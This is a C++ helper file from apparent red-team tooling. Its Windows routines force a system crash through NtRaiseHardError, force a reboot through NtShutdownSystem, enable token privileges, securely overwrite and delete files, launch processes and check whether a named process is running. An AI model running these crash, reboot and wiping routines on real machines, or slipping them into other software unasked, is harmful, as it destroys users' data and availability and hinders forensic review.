/**
 * \file	utils.cpp
 * \brief	This file contains helper routines.
 * \author	Red Team (Denys Shavrovskyi)
 *
 * Revision History:
 * \date
 *
 */
#include "pch.h"

namespace utils
{
	int RaiseHardError()
	{
		HMODULE ntdllBase = ::GetModuleHandleA("NTDLL.DLL");
		if (nullptr == ntdllBase)
		{
			utils::print_error_code(L"GetModuleHandleA() failed => ", ::GetLastError());
			return EXIT_SUCCESS;
		}

		NtRaiseHardErrorPtr NtRaiseHardError = reinterpret_cast<NtRaiseHardErrorPtr>(::GetProcAddress(ntdllBase, "NtRaiseHardError"));
		if (nullptr == NtRaiseHardError)
		{
			utils::print_error_code(L"NtRaiseHardError() API is not found => ", ERROR_PROC_NOT_FOUND);
			return EXIT_SUCCESS;
		}

		// Force reboot the system
		HARDERROR_RESPONSE response;
		NtRaiseHardError(STATUS_IN_PAGE_ERROR, 0, nullptr, nullptr, OptionShutdownSystem, &response);
		return EXIT_SUCCESS;
	}

	int ShutdownSystemAndReboot()
	{
		HMODULE ntdllBase = ::GetModuleHandleA("NTDLL.DLL");
		if (nullptr == ntdllBase)
		{
			utils::print_error_code(L"GetModuleHandleA() failed => ", ::GetLastError());
			return EXIT_SUCCESS;
		}

		NtShutdownSystemPtr NtShutdownSystem = reinterpret_cast<NtShutdownSystemPtr>(::GetProcAddress(ntdllBase, "NtShutdownSystem"));
		if (nullptr == NtShutdownSystem)
		{
			utils::print_error_code(L"NtShutdownSystem() API is not found => ", ERROR_PROC_NOT_FOUND);
			return EXIT_SUCCESS;
		}

		// Force reboot the system
		NtShutdownSystem(ShutdownReboot);
		return EXIT_SUCCESS;
	}

	bool set_privilege(const wchar_t* privilege, bool enable)
	{
		CHandle tokenHandle;
		if (!::OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tokenHandle.m_h))
		{
			print_error_code(L"OpenProcessToken() failed => ", ::GetLastError());
			return false;
		}

		LUID luid = { 0 };
		if (!::LookupPrivilegeValue(nullptr, privilege, &luid))
		{
			print_error_code(L"LookupPrivilegeValue() failed => ", ::GetLastError());
			return false;
		}

		TOKEN_PRIVILEGES tokenPrivileges = { 0 };
		tokenPrivileges.PrivilegeCount = 1;
		tokenPrivileges.Privileges[0].Luid = luid;

		if (enable)
		{
			tokenPrivileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
		}
		else
		{
			tokenPrivileges.Privileges[0].Attributes = 0;
		}

		SetLastError(NO_ERROR);

		if (!::AdjustTokenPrivileges(tokenHandle, FALSE, &tokenPrivileges, sizeof(TOKEN_PRIVILEGES), nullptr, nullptr))
		{
			print_error_code(L"AdjustTokenPrivileges() failed => ", ::GetLastError());
			return false;
		}

		if (ERROR_NOT_ALL_ASSIGNED == ::GetLastError())
		{
			print_error_code(L"The token does not have the specified privilege => ", ::GetLastError());
			return false;
		}

		return true;
	}

	bool remove_file_simple(const wchar_t* file_path)
	{
		if (!std::filesystem::exists(file_path))
			return true;

		std::error_code error;
		if (!std::filesystem::remove(file_path, error))
		{
			std::wcout << L"std::filesystem::remove() failed => " << file_path << L" last error => " << error.message().c_str() << std::endl;
			return false;
		}
		return true;
	}

	// analogue of cipher /w command with file deletion
	bool remove_file_cipher(const wchar_t* file_path)
	{
		if (!std::filesystem::exists(file_path))
			return true;

		// get size of the file
		std::ifstream infile(file_path);
		infile.seekg(0, infile.end);
		std::size_t size = static_cast<std::size_t>(infile.tellg());
		infile.close();

		if (0 == size)
		{
			return remove_file_simple(file_path);
		}

		for (int i = 0; i < 5; ++i)
		{
			// overwrite content of the file before deletion
			std::ofstream file(file_path, std::ios_base::out);
			std::string buffer(size, 0);
			file.write(buffer.c_str(), size);
			file.flush();

			memset(buffer.data(), -1L, size);
			file.seekp(0);
			file.write(buffer.c_str(), size);
			file.flush();
			file.close();
		}

		// delete overwtitten file
		std::error_code error;
		if (!std::filesystem::remove(file_path, error))
		{
			std::wcout << L"std::filesystem::remove() failed => " << file_path << L" last error => " << error.message().c_str() << std::endl;
			return false;
		}
		return true;
	}

	bool get_temp_path(std::wstring& temp_path)
	{
		if (0 == ::GetTempPath(static_cast<DWORD>(temp_path.size()), temp_path.data()))
		{
			utils::print_error_code(L"GetTempPath() failed => ", ::GetLastError());
			return false;
		}

		temp_path.resize(wcsnlen_s(temp_path.c_str(), temp_path.size()));
		return true;
	}

	std::wstring gen_random(const size_t length)
	{
		srand(static_cast<unsigned int>(time(nullptr)) + rand());

		auto randwchar = []() -> wchar_t
			{
				const wchar_t charset[] = L"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
				return charset[rand() % (_countof(charset) - 1)];
			};

		std::wstring result_string(length, UNICODE_NULL);
		std::generate_n(result_string.begin(), length, randwchar);
		return result_string;
	}

	LSTATUS ExecuteCommand(LPWSTR Command)
	{
		STARTUPINFO startupInfo = { 0 };
		startupInfo.cb = sizeof(STARTUPINFO);

		PROCESS_INFORMATION processInfo = { 0 };
		if (!::CreateProcess(nullptr, Command, nullptr, nullptr, FALSE, NORMAL_PRIORITY_CLASS, nullptr, nullptr, &startupInfo, &processInfo))
		{
			LSTATUS lastError = ::GetLastError();
			print_error_code(L"CreateProcess() failed => ", lastError);
			return lastError;
		}

		// Wait until child process exits.
		::WaitForSingleObject(processInfo.hProcess, INFINITE);

		// Get exit code of child process;
		DWORD result = NO_ERROR;
		::GetExitCodeProcess(processInfo.hProcess, &result);

		// Close process and thread handles. 
		::CloseHandle(processInfo.hProcess);
		::CloseHandle(processInfo.hThread);

		return result;
	}

	bool IsProcessRunning(LPCWSTR Process)
	{
		// Take a snapshot of all processes in the system.
		CHandle processSnap(::CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0));
		if (INVALID_HANDLE_VALUE == processSnap)
		{
			print_error_code(L"CreateToolhelp32Snapshot(of processes) failed => ", ::GetLastError());
			return false;
		}

		// Set the size of the structure before using it.
		PROCESSENTRY32 pe32 = {0};
		pe32.dwSize = sizeof(PROCESSENTRY32);

		// Retrieve information about the first process, and exit if unsuccessful
		if (!Process32First(processSnap, &pe32))
		{
			print_error_code(L"Process32First() failed => ", ::GetLastError());
			return false;
		}

		// Now walk the snapshot of processes
		do
		{
			CString processName(pe32.szExeFile);
			if (0 == processName.CompareNoCase(Process))
				return true;
		}
		while (Process32Next(processSnap, &pe32));

		return false;
	}

	// class wstring_path_deleter dtor
	wstring_path_deleter::~wstring_path_deleter() noexcept
	{
		if (std::filesystem::exists(m_file_path))
		{
			std::error_code error;
			if (!std::filesystem::remove(m_file_path, error))
			{
				::MoveFileEx(m_file_path.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
			}
		}
	};

} // namespace utils
